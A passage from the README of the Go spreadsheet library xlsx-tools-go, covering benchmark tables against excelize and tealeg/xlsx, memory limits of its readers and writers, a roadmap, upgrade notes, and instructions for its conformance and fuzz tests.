`CompressionFast` applies to all sheets. It works in `CSVToXlsx`, `JSONToXlsx`, `XlsToXlsx` and `Convert`, in their `Writer` options. It does not change the cells. The file is a normal zip file, and the readers of this library open it as before. Choose it when CPU time is more important than file size, for example for a file that you send once over a fast network. Keep the default for a file that you store or send over a slow link. Measure on your data: the gain depends on the text in your cells.

#### CPU time with 2 CPUs

These numbers are for 1,000,000 rows. A second CPU does not make the work smaller. The garbage collector can use it, and then the CPU time increases.

| Library | 1 CPU: time | CPU | 2 CPUs: time | CPU |
|---|---|---|---|---|
| **xlsx-tools-go, `WriteRows` (reused rows)** | **4.11 s** | **4.12 s** | **5.20 s** | **5.58 s** |
| **xlsx-tools-go, `WriteRows` (new rows)** | **5.96 s** | **5.96 s** | **6.65 s** | **8.23 s** |
| **xlsx-tools-go, `WriteValues` (reused rows)** | **3.40 s** | **3.41 s** | **3.68 s** | **3.85 s** |
| **xlsx-tools-go, `WriteValues` (new rows)** | **4.21 s** | **4.22 s** | **4.28 s** | **4.87 s** |
| **xlsx-tools-go, `WriteRows` (`Async: true`, reused rows)** | **4.06 s** | **4.07 s** | **4.57 s** | **6.51 s** |
| excelize (StreamWriter) | 5.58 s | 5.60 s | 5.62 s | 5.99 s |

- The default writer is not faster with 2 CPUs. A second CPU lets the garbage collector run in parallel, and the CPU time goes up. With `WriteRows` and reused rows, the time is 5.20 s against 4.11 s, and the CPU time is 5.58 s against 4.12 s.
- With reused rows, the CPU time of this library is below excelize. `WriteRows` uses 4.12 s against 5.60 s at 1 CPU, and 5.58 s against 5.99 s at 2 CPUs. `WriteValues` uses 3.41 s and 3.85 s.
- With `WriteRows` and new rows, the CPU time is about the same as excelize at 1 CPU (5.96 s against 5.60 s). At 2 CPUs it is above excelize: 8.23 s against 5.99 s. With `WriteValues` and new rows, it is below excelize: 4.22 s and 4.87 s.
- `Async: true` at 2 CPUs uses about 17% more CPU time than the default (6.51 s against 5.58 s). It saves 0.6 s of wall time in this run (4.57 s against 5.20 s). Wall times at 2 CPUs change from run to run. Measure the saving on your own hardware.

Use `Async` only when both of these are true:

- A CPU is free while the export runs.
- Wall time is more important than CPU time.

```go
fast, err := xlsx.NewWriter(output, xlsx.Options{Async: true})
if err != nil {
	return err
}
if _, err := fast.Close(); err != nil {
	return err
}
```

With `Async`, the compression runs at the same time as your code that makes the rows. The file is the same, byte for byte. On a busy server, or with many exports at the same time, the total CPU time is the cost, so keep the default.

To cut the CPU time itself, use the two options that do not need a second CPU:

- [`Options.Compression`](#compression) with `CompressionFast` cuts the time of deflate, which is most of the CPU time. The file is larger.
- [`WriteValues`](#write-plain-values) cuts the garbage and the copy of cells for rows of plain values. Reuse your slices (see [Reuse your rows](#reuse-your-rows)).

For a batch job, the garbage collector can still use more than one CPU. `GOGC` changes the garbage collector of the full program, so test it with your program. The library does not change these settings.

### Read

Time, CPU and peak memory to read all rows of a file at 1 CPU.

| File | Rows | Library | Time | CPU | Peak memory |
|---|---|---|---|---|---|
| .xlsx, plain text | 100,000 | **xlsx-tools-go** | **0.42 s** | **0.43 s** | **14 MB** |
| .xlsx, plain text | 100,000 | excelize (Rows iterator) | 4.39 s | 4.40 s | 20 MB |
| .xlsx, plain text | 100,000 | tealeg/xlsx | 5.34 s | 5.37 s | 400 MB |
| .xlsx, plain text | 1,000,000 | **xlsx-tools-go** | **3.89 s** | **3.90 s** | **15 MB** |
| .xlsx, plain text | 1,000,000 | excelize (Rows iterator) | 43.9 s | 43.9 s | 21 MB |
| .xlsx, plain text | 1,000,000 | tealeg/xlsx | - | - | Out of memory at 2 GB |
| .xlsx, shared strings | 100,000 | **xlsx-tools-go** | **0.31 s** | **0.32 s** | **25 MB** |
| .xlsx, shared strings | 100,000 | excelize (Rows iterator) | 2.88 s | 2.90 s | 145 MB |
| .xlsx, shared strings | 100,000 | tealeg/xlsx | 4.59 s | 4.64 s | 412 MB |
| .xlsx, shared strings | 1,000,000 | **xlsx-tools-go** | **3.20 s** | **3.21 s** | **118 MB** |
| .xlsx, shared strings | 1,000,000 | excelize (Rows iterator) | 32.4 s | 32.4 s | 235 MB |
| .xlsx, shared strings | 1,000,000 | tealeg/xlsx | - | - | Out of memory at 2 GB |

excelize `GetRows` keeps all rows in memory. For 1,000,000 rows of plain text it takes 43.7 s and 640 MB at 1 CPU. At 2 CPUs, this library reads 1,000,000 rows of plain text in 4.43 s. It uses 5.12 s of CPU and 15 MB. A second CPU does not make the read faster.

#### Read .xls, HTML and SpreadsheetML files

| File | Rows | Time | CPU | Peak memory |
|---|---|---|---|---|
| .xls, 1 sheet | 65,536 | 0.16 s | 0.16 s | 9 MB |
| .xls, 16 sheets | 1,048,576 | 2.49 s | 2.51 s | 12 MB |
| HTML table (text file) | 1,048,576 | 6.95 s | 6.95 s | 9 MB |
| SpreadsheetML 2003 (text file) | 1,048,576 | 6.10 s | 6.10 s | 9 MB |

The run has no result for an .xls file of 16 sheets with shared strings, because the input was not made.

#### Read and write formulas

| Test | Rows | Time | CPU | Peak memory |
|---|---|---|---|---|
| Write formulas | 100,000 | 1.56 s | 1.44 s | 16 MB |
| Write formulas | 1,000,000 | 12.7 s | 12.7 s | 17 MB |
| Read formulas, plain text | 100,000 | 0.49 s | 0.50 s | 10 MB |
| Read formulas, plain text | 1,000,000 | 5.13 s | 5.13 s | 10 MB |
| Read formulas, shared strings | 100,000 | 0.53 s | 0.53 s | 10 MB |
| Read formulas, shared strings | 1,000,000 | 5.26 s | 5.27 s | 10 MB |

### Convert

| Conversion | Rows | Time | CPU | Peak memory |
|---|---|---|---|---|
| .xlsx to CSV | 100,000 | 0.46 s | 0.46 s | 10 MB |
| .xlsx to CSV | 1,000,000 | 4.70 s | 4.70 s | 10 MB |
| CSV to .xlsx | 100,000 | 0.44 s | 0.44 s | 9 MB |
| CSV to .xlsx | 1,000,000 | 4.27 s | 4.27 s | 10 MB |
| .xlsx to NDJSON | 100,000 | 0.44 s | 0.45 s | 10 MB |
| .xlsx to NDJSON | 1,000,000 | 4.58 s | 4.58 s | 10 MB |
| NDJSON to .xlsx | 100,000 | 0.56 s | 0.56 s | 9 MB |
| NDJSON to .xlsx | 1,000,000 | 5.66 s | 5.66 s | 10 MB |

The memory tests convert 200,000 rows in each of the 4 directions. The heap after a full garbage collection stays at 0.6 MB (.xlsx to CSV and JSON) and at 2.1 MB (CSV and JSON to .xlsx). The spread is less than 0.2 MB. In a test, the destination does not accept data. The source then stops at approximately 2,300 rows.

### Pictures and charts

These numbers are for 1,000,000 rows at 1 CPU.

| Test | Time | CPU | Peak memory |
|---|---|---|---|
| Without pictures | 2.11 s | 2.14 s | 81 MB |
| With pictures | 7.24 s | 7.08 s | 86 MB |
| Without charts | 3.80 s | 3.80 s | 15 MB |
| With 4 charts | 3.87 s | 3.88 s | 14 MB |

A test writes 200,000 rows with 4 charts, and the heap changes by less than 4 MB. See `bench/images` and `bench/charts`.

### Fill a template

This run is separate from the runs above. The versions are xlsx-tools-go v0.18.0 and excelize v2.11.1 (range mode). The limits are 1 CPU, a 2 GB memory limit and no swap. Each number is the median of 9 runs, from the run of 2026-12-20. The program fills a template with a table, a chart and a totals row below the data. "Time" is the fill time that the program reports, without the start of the process. The numbers in brackets are the fastest and the slowest of the 9 runs.

| Rows | Library | Time | CPU | Peak memory |
|---|---|---|---|---|
| 10,000 | **xlsx-tools-go, `WriteValues`** | **0.06 s (0.04-0.20)** | **0.06 s** | **9 MB** |
| 10,000 | **xlsx-tools-go, `WriteObjects`** | **0.05 s (0.04-0.58)** | **0.07 s** | **9 MB** |
| 10,000 | excelize (range mode) | 0.41 s (0.31-0.99) | 0.41 s | 65 MB |
| 100,000 | **xlsx-tools-go, `WriteValues`** | **0.52 s (0.40-0.73)** | **0.52 s** | **10 MB** |
| 100,000 | **xlsx-tools-go, `WriteObjects`** | **0.53 s (0.49-1.11)** | **0.54 s** | **10 MB** |
| 100,000 | excelize (range mode) | 3.83 s (3.36-5.66) | 3.84 s | 534 MB |
| 1,000,000 | **xlsx-tools-go, `WriteValues`** | **4.22 s (3.95-5.99)** | **4.22 s** | **10 MB** |
| 1,000,000 | **xlsx-tools-go, `WriteObjects`** | **5.55 s (5.00-6.25)** | **5.51 s** | **10 MB** |
| 1,000,000 | excelize (range mode) | - | - | Out of memory at 2 GB |

At 100,000 rows, `WriteValues` fills the template in 0.52 s of CPU time with 10 MB peak memory on 1 CPU. `WriteObjects` takes 0.54 s. Peak memory stays between 8 MB and 11 MB from 1,000 to 1,000,000 rows. excelize v2.11.1 (range mode) takes 3.84 s of CPU time and 534 MB at 100,000 rows. At 1,000,000 rows it is out of memory at 2 GB.

The npm 0.28.3 reader checked the output files of the first run. The xlsx-tools-go files keep the values, the row formulas, the totals range, the styles, the date format, the table range and the chart series. In the excelize files, the chart series stays at `Data!$C$2:$C$2`.

### How memory stays flat

Memory stays flat for any number of rows when you obey these rules:

1. Send rows in parts, for example 1,000 rows for each call. The HTML of one `WriteChunk` call, or the rows of one `WriteRows` call, stay in memory until the call is complete.
2. Set `ColumnWidths` or `Columns` for very long text. Without fixed widths, the writer keeps the first 1,000 rows in memory to calculate the widths. It keeps 131,072 cells or 1,048,576 characters of text at most.
3. Keep the number of different styles low. The writer keeps each different style in memory until the end of the file.
4. Call `Abort` when something fails. An old file at the path does not change. It also closes the output with the cause, if the output has a `CloseWithError` method, so that `Abort` does not wait for a blocked reader.
5. Call the methods of one writer from one goroutine. Only `Abort` is safe from another goroutine.

The parts of memory that grow have a hard limit. See [Memory of the writer](#memory-of-the-writer) and [Limits](#limits).

### Memory of the writer

| What | Size |
|---|---|
| Rows of one call | The HTML of one `WriteChunk` call, or the rows of one `WriteRows` call, stay in memory until the call is complete. |
| XML of one long row | Pieces of 256 KiB go to the zip. |
| Width sample | 35 MB at most, until the writer knows the widths. |
| Merged cells | 12 bytes for each merged cell, until the sheet is complete. 12.6 MB for 1,048,576 merged cells. |
| Different styles | One entry for each style, until the end of the file. |
| Dropdown lists | One entry for each column, 255 characters at most, until the end of the sheet. |
| Array formula ranges | One number for each column, 64 KiB at most. |
| Formulas and links | Only while the writer writes the row. A link does not use a `<hyperlinks>` element, because this element would keep all links until the end of the sheet. |
| Pictures | No picture bytes. A different picture uses about 100 bytes in memory (offset, size, type, hash). The writer also remembers each different HTML `src`, file path and data URI. Each different picture goes one time to a temporary file in `TempDir`, with mode `0600`. The anchors of a sheet go to a second temporary file. The writer removes both files when the export ends, on `Abort` and on an error. The media parts of the file use deflate level 1. |
| Charts | A small description for each chart, until its sheet closes. |
| A file with a password | Buffers of a fixed size. The package goes encrypted to a temporary file in `TempDir`, with mode `0600`. |
| `Convert` | All rows of the HTML. |

### Memory of the reader

The reader holds one block of 64 KiB of the sheet and one row. It reads the next block when your loop asks for the next row. These parts stay in memory until the sheet or the file ends. Each has a size and a hard limit. The limits are in [Limits](#limits). Past a limit, the reader stops with a `*ReadError`.

| What | Size |
|---|---|
| Shared strings, until `Close()` | The text bytes and 6 bytes for each string, counted. 73.9 bytes of heap for each string of 67 bytes, measured with 100,000 strings |
| Cell styles | 1 byte for each style |
| Zip directory | 163 bytes for each entry, measured (20,000 entries use 3.3 MB) |
| Sheet list and relationships | small |
| One XML token (text, attribute) | kept only when incomplete at the end of a block |
| One row | 64 bytes for each cell, and its text |
| Shared formulas, only with `Formulas` | 320 bytes for each master, and its text and references, until the last row of the master |
| One zip entry | 2 buffers of 32 KiB and the inflate state. Nothing grows |
| All zip entries together | 1 counter |
| Text that the workbook gives out | 1 counter |

A file with many different strings needs memory for them. Set `MaxSharedStringBytes` higher only when you have the memory. The test `TestReadingManyRowsKeepsTheHeapFlat` reads 200,000 rows and checks that the heap after a garbage collection does not change.

The library packs the text of a shared string. If you keep a `Text` value, you keep a chunk of approximately 64 KiB of the table. Copy the text with `strings.Clone` to avoid this.

#### Memory of the reader for .xls files

An `.xls` file has the same shared string, style and sheet limits. These parts are also in memory:

| What | Size |
|---|---|
| Compound file header | 512 bytes |
| List of FAT sectors | 4 bytes for each FAT sector |
| FAT | the FAT, or one sector of 512 or 4,096 bytes |
| Sector list of the Workbook stream | 4 bytes for each sector of the stream, kept after the first read |
| Visited bitset | 1 bit for each sector, for one chain walk |
| Directory table, only while the file opens | 26 bytes for each entry |
| Mini stream (a Workbook stream below 4,096 bytes) | the stream, kept after the first read |
| Read buffer | 64 KiB for each read of a sheet |
| One record | one carry buffer of 8,228 bytes |
| Style flags | 1 byte for each style (2 bytes while the pass runs) |
| Custom number formats, only while the pass runs | a map |
| Row presence | 8 KiB |
| Sort window | 1,024 rows of 256 values, and their text |
| Nested substreams | a counter |
| All streams together | 1 counter |

The reader walks each chain of the compound file one time and keeps the list. A seek to a sheet is an index into the list. Each chain walk has a visited bitset, so a loop in a damaged file causes `CodeBadXLS` at once. A damaged file cannot make the reader walk a chain again for each sector, for each sheet or for each `Rows` call. The work is linear in the file size. Tests count the reads for a mini stream behind a long, jumping chain, for 3,000 seeks and for 4,096 sheets. `FuzzXLS` runs mutated files through the reader. The test `TestReadingManyXlsRowsKeepsTheHeapFlat` reads 262,144 rows and checks that the heap does not change.

Each sheet has a byte range in the Workbook stream. At open, the reader checks that the sheet offsets are different, inside the stream and after the end of the workbook globals. Else it stops with `CodeBadXLS`. The range of a sheet ends at the start of the next sheet in offset order, or at the end of the stream. A sheet that runs past its range causes `CodeBadXLS` when you read it. The ranges do not overlap. Thus a loop over all sheets reads each byte of the Workbook stream one time at most, also for a damaged file with 4,096 sheets. Files that Excel and SheetJS write are not affected. Set `WithMaxUncompressedBytes` to limit the total number of bytes that one workbook reads.

#### Memory of the reader for .ods files

The reader never loads `content.xml`. It keeps these parts.

| What | Size |
|---|---|
| Sheet names and byte ranges | 4,096 sheets, 1,024 characters for each name |
| Names of hidden table styles, only during the open | 65,536 names, 4,194,304 characters |
| Names of cell styles and number formats, until the first read of rows with dates. Until the workbook closes, if all reads have `SerialDates`. | 131,072 styles, 65,536 formats, 4,194,304 characters, for each of 2 parts |
| One block of input and the token that is not complete at its end | 64 KiB, and a token of up to 1 MiB |
| One row | 64 bytes for each cell, and its text |
| Temporary file for many sheets | on disk, 4 GiB at most |

The open reads `content.xml` one time to find the sheets. A repeated row is in memory one time, and your loop gets one copy at a time. The memory tests check that the heap after a garbage collection stays below 16 MB.

#### Memory of the reader for HTML, SpreadsheetML and tab-separated text

HTML, SpreadsheetML and tab-separated files keep these parts in memory:

| What | Size |
|---|---|
| Sheet ranges | 16 bytes for each sheet |
| SpreadsheetML date styles | the ids of the date styles |
| CSS classes | a small map |
| `rowspan` state | 64 KiB, made at the first `rowspan` |
| One block and one token | 64 KiB and the token that is not complete |
| One row | 64 bytes for each cell, and its text |

An HTML file reads each byte at most 17 times when you read all tables (nesting of 16 levels, and the pass at open). A SpreadsheetML file reads each byte 2 times. `WithMaxUncompressedBytes` counts the bytes that the reader reads from the file in all passes. `WithMaxTextBytes` and `WithMaxTextChars` count the text. `WithMaxSourceBytes` limits the size.

The tests read 262,144 rows of HTML, SpreadsheetML and tab-separated text with a 48 MB heap limit. The heap after a garbage collection does not change. Other tests read 1,000,000 tiny cells in 100,000 rows and a 50 MB `data:` URI. They read an unclosed comment, script or style of 40 MB and 100,000 nested `<div>` tags. They read an HTML row of 16,384 cells with a `rowspan` of 65,534.

### Memory of the conversions

Each buffer that holds input has a limit. The limits are in [Limits](#limits).

| What stays in memory | Size |
|---|---|
| A piece of the input | 64 KiB |
| One CSV field, one CSV record, one JSON object | Each has a limit. |
| The start of a CSV file, for `"auto"` | The detection uses the characters that it has. |
| The parsed fields of one JSON object | 64 bytes for each top-level key, and the text of the values. A record of 16 MiB with very many short keys can use approximately 250 MB. Set `MaxRecordBytes` lower for input that you do not trust |
| The text that waits for the destination | 64 KiB |
| Rows for the writer | 1 row |
| The CSV writer: text that waits for the output | 64 KiB. It keeps no rows. |

The reader and the writer keep their own tables. See [Memory of the reader](#memory-of-the-reader) and [Memory of the writer](#memory-of-the-writer). The buffer of a CSV record and the buffer of a JSON object shrink again after a large one. `XlsToXlsx` holds one row of the source, and the writer holds the rows of its width sample and its styles. Its output follows the number of cells in the source.

### Run the benchmarks

| Command | What it measures |
|---|---|
| `go test -run '^$' -bench Export -benchmem` | Write. |
| `go run ./bench/read file.xlsx` | Read of an `.xlsx` file. Time and peak memory. |
| `go test -run '^$' -bench Read -benchmem` | Read of `.xlsx` files. |
| `go run ./bench/read /tmp/xlsx-compare-read-xls-plain-1.xls` | Read of an `.xls` file. |
| `go test -run '^$' -bench ReadXls -benchmem` | Read of `.xls` files. |
| `go run ./bench/read bench-html-1048576.html` | Read of an HTML file. |
| `go run ./bench/convert OPERATION INPUT OUTPUT` | The conversions. |
| `go run ./bench/images` | Pictures. |
| `go run ./bench/charts` | Charts. |

The write tables come from `bench/compare`. Run `go build .` in that folder, then `./compare ours-reuse write 1000000`. Use `ours` for new rows, `ours-values-new` and `ours-values-reuse` for `WriteValues`, and `ours-async` for `Async: true`. Add `-fast` for `CompressionFast`, for example `./compare ours-reuse-fast write 1000000`. The folder README has the full list.

## Instructions for AI agents

This repository has instructions for AI coding agents:

- [`skills/xlsx-tools-go/SKILL.md`](https://github.com/faber-eng/xlsx-tools-go/blob/main/skills/xlsx-tools-go/SKILL.md): how to use the library in your application.
- [`AGENTS.md`](https://github.com/faber-eng/xlsx-tools-go/blob/main/AGENTS.md): how to work on this repository.

To use the skill with Claude Code, copy it into your project:

```sh
curl -o .claude/skills/xlsx-tools-go/SKILL.md --create-dirs https://raw.githubusercontent.com/faber-eng/xlsx-tools-go/main/skills/xlsx-tools-go/SKILL.md
```

Other agents can read the same file. It is a Markdown file.

## Roadmap

### Done

- [x] Streaming `.xlsx` writer: styles, sheets, types
- [x] Step 1: formulas, links, dropdown lists and objects
- [x] Step 2: streaming `.xlsx` reader
- [x] Step 3: CSV and JSON conversion, and the command line tool
- [x] Step 4: `.xls` reader
- [x] Step 4b: HTML, XML and text files with an `.xls` name
- [x] Step 5: pictures
- [x] Step 6: charts
- [x] Step 6b: read formulas
- [x] Step 6c: column width rules and input encodings
- [x] Step 7: fill templates
- [x] Step 8: read `.ods` files

### Next

- [x] Step 9, first part: open `.xlsx` and `.xls` files with a password
- [x] Step 9, second part: save `.xlsx` files with a password
- [x] Step 9, third part: sheet protection
- [x] Step 9, fourth part: conditional formats
- [x] Step 9, fifth part: rich text in a cell
- [x] Step 9, sixth part: comments
- [x] Speed pass and API review
- [ ] 1.0.0

Each step keeps the same flat memory.

```mermaid
flowchart TB
    subgraph p1["Phase 1: generate large Excel files"]
        direction LR
        done["Done<br/>Streaming writer, styles,<br/>sheets, types, Go version"] --> s1["1. Done: export gaps<br/>Formulas, links,<br/>dropdowns, objects"]
    end
    subgraph p2["Phase 2: read, write and convert"]
        direction LR
        s2["2. Done: streaming<br/>.xlsx reader"] --> s3["3. Done: CSV and JSON<br/>conversion, CLI"]
    end
    subgraph p3["Phase 3: sheet processing and generation"]
        direction LR
        s4["4. Done: .xls reader"] --> s4b["4b. Done: HTML and XML<br/>files named .xls"] --> s5["5. Done: images"] --> s6["6. Done: charts"] --> s6b["6b. Done: read formulas"] --> s6c["6c. Done: column width,<br/>input encodings"] --> s7["7. Done: fill templates"]
        s7 --> s8["8. Done: read .ods"] --> s9b["9. Done: sheet protection,<br/>conditional formats"] --> s9r["9. Done: rich text"] --> s9["9. Done: comments"] --> sp["Done: speed pass,<br/>API review"] --> s10["1.0.0"]
    end
    p1 --> p2 --> p3

    classDef finished fill:#257de0,stroke:#257de0,color:#ffffff
    classDef planned fill:#ffffff,stroke:#a8a8a8,color:#191919
    class done,s1,s2,s3,s4,s4b,s5,s6,s6b,s6c,s7,s8,s9b,s9r,s9,sp finished
    class s10 planned
    style p1 fill:#f6f6f6,stroke:#c2c2c2
    style p2 fill:#f6f6f6,stroke:#c2c2c2
    style p3 fill:#f6f6f6,stroke:#c2c2c2
```

Not planned: `.xlsb` and other old formats, writing `.xls`, pivot tables, a formula calculation engine, and the browser.

The full plan is at <https://xlsx-tools-go.faberengineering.tech/roadmap/>.

## Upgrade from an earlier version

Read [CHANGELOG.md](https://github.com/faber-eng/xlsx-tools-go/blob/main/CHANGELOG.md) for the full list of changes. The sections "Changed" tell you what to change in your code.

### Upgrade from v0.14

- **The writer is synchronous by default.** Before, it compressed the sheet in a second goroutine. Now it does all the work in the goroutine that calls it, and it starts no goroutine. The files do not change. To get the old behavior, set `Options.Async` to `true`. It saves wall time only when a CPU is free and your rows are cheap to make. It costs more CPU time. The conversions (`CSVToXlsx`, `JSONToXlsx`, `XlsToXlsx`, `Convert`) use the default. To set `Async` in them, use their `Writer` options.
- **Date text with `Z` or an offset gives the UTC clock time.** Before, the writer changed the instant to the time zone of `Options.Location`. Now `2026-12-05T14:30:00+02:00` is 12:30 on 5 December in the cell, on every computer. If you relied on the local time, convert the text to a `time.Time` before you write it. `CSVToXlsx` and `JSONToXlsx` with types now make date cells from a date and time with `Z` or an offset. Before, these cells were text. To keep text, set `NoTypes` for CSV, or do not set `Types` for JSON. The reader gives a `time.Time` for such text in an HTML table or in tab-separated text, and for a `t="d"` cell of an `.xlsx` file. Its clock time is the UTC time of the text. Before, a `t="d"` cell gave the exact instant.
- **A date and time after 9999-12-31 23:59:59.999 stays text**, also when it comes from a `time.Time`.
- **A bad `VerticalAlign` in a cell** causes the error `Cell style: VerticalAlign must be "top", "center" or "bottom"`. The message did not have this text before.
- **`Options.SheetState`, `WithSheetState` and `Collect` are new.** Your code does not change. The conversions refuse `Writer.SheetState`.

## Work on this repository

```sh
go test -race ./...
go vet ./...
gofmt -l .
```

The test `TestConformance` compares the output with files in `testdata/conformance`. The test `TestReaderConformance` compares the rows that the reader gives with the rows that the npm package gives for each file in `testdata/read/files`. The test `TestConvertConformance` compares the output of the four conversions with the output of the npm package for each case in `testdata/convert`. It feeds each input in 3 ways: whole, 7 bytes at a time and 1 byte at a time. The test `TestXlsReaderConformance` does the same for each file in `testdata/read/xls/files`. These files are:

- real files that Excel and SheetJS saved,
- files that a port of the npm test builder wrote,
- the file that the npm fuzz test found.

The test `TestTextConformance` does the same for each file in `testdata/read/text/files`. The files are the Excel and hand-written text fixtures of the npm package and the hostile cases. The hostile cases are billion laughs, XXE, deep nesting, huge attributes, unclosed tags, `rowspan` amplification, invalid encodings, NUL bytes and the limits. The test compares the rows and the error codes for a path, an `io.ReaderAt` and a stream. The generators of the npm package 0.39.1 write the same files in `testdata/read` and `testdata/convert`. The test `TestCSVWriterConformance` compares the CSV writer with the npm package for each case in `testdata/csvwriter`. The generator with the npm package 0.39.1 writes the same files. To make these files again, run `node csv-writer.mjs` in `conformance`. It uses the pinned npm package. To use an npm checkout, set `XLSX_TOOLS_PACKAGE` to the path of its `dist/index.js`. To make the other files again after you change a case:

```sh
cd conformance
npm install
npm run generate
npm run generate:read
npm run generate:xls
npm run generate:text
npm run generate:convert
npm run generate:chart-range
npm run generate:formulas
```

`FuzzXLS` is a native fuzz test. Run it for 10 minutes after each change of the .xls reader:

```sh
go test -run '^$' -fuzz FuzzXLS -fuzztime 10m
go test -run '^$' -fuzz FuzzTextWorkbook -fuzztime 10m
go test -run '^$' -fuzz FuzzChartRange -fuzztime 3m
go test -run '^$' -fuzz FuzzFormula -fuzztime 10m
go test -run '^$' -fuzz FuzzODSRows -fuzztime 10m -fuzzminimizetime 1x
```

`FuzzTextWorkbook` does the same for the HTML, SpreadsheetML and tab-separated readers. Its seeds are the files in `testdata/read/text/files`. `TestTextWorkbookMutants` runs mutants of the seeds with a fixed seed on each test run. `FuzzFormula` changes the formula text and the formula elements of `.xlsx` and SpreadsheetML files. It checks three things. The tokenizer keeps each text that has no reference. A read with `Formulas` gives the same results as a read without it. All errors are `*ReadError`. `TestFormulaMutants` runs 4,000 mutants on each test run. `TestFormulaConformance` compares the formula values with the npm package for each file in `testdata/formulas/files`.

Read [`AGENTS.md`](https://github.com/faber-eng/xlsx-tools-go/blob/main/AGENTS.md) and [`MEMORY.md`](https://github.com/faber-eng/xlsx-tools-go/blob/main/MEMORY.md) before you change the code.

## Words in this document

| Word | Meaning |
|---|---|
| Stream | Data that moves in parts. The library writes each part and then forgets it. |
| Escape | Change `<`, `>`, `&` and quotes to codes, so that text cannot change the HTML. |
| Page | A group of rows that your code reads from the database in one query. |
| Workbook file | A file that the reader opens: `.xlsx`, `.xls`, `.ods`, an HTML table, a SpreadsheetML 2003 file or tab-separated text. |
| Peak memory | The peak working set of the process: the largest amount of memory that it holds during an action. |
| Cell slot | One place in a row, from column A to the last cell of the row. The empty cells before a cell also use slots. |
| BIFF8 | The binary format of Excel 97-2003 `.xls` files. |
| SpreadsheetML | The XML format of Excel "XML Spreadsheet 2003" files. |

## License

MIT. See [LICENSE](https://github.com/faber-eng/xlsx-tools-go/blob/main/LICENSE). The text decoders use the index tables of the WHATWG Encoding Standard. See [THIRD_PARTY_NOTICES.md](https://github.com/faber-eng/xlsx-tools-go/blob/main/THIRD_PARTY_NOTICES.md).
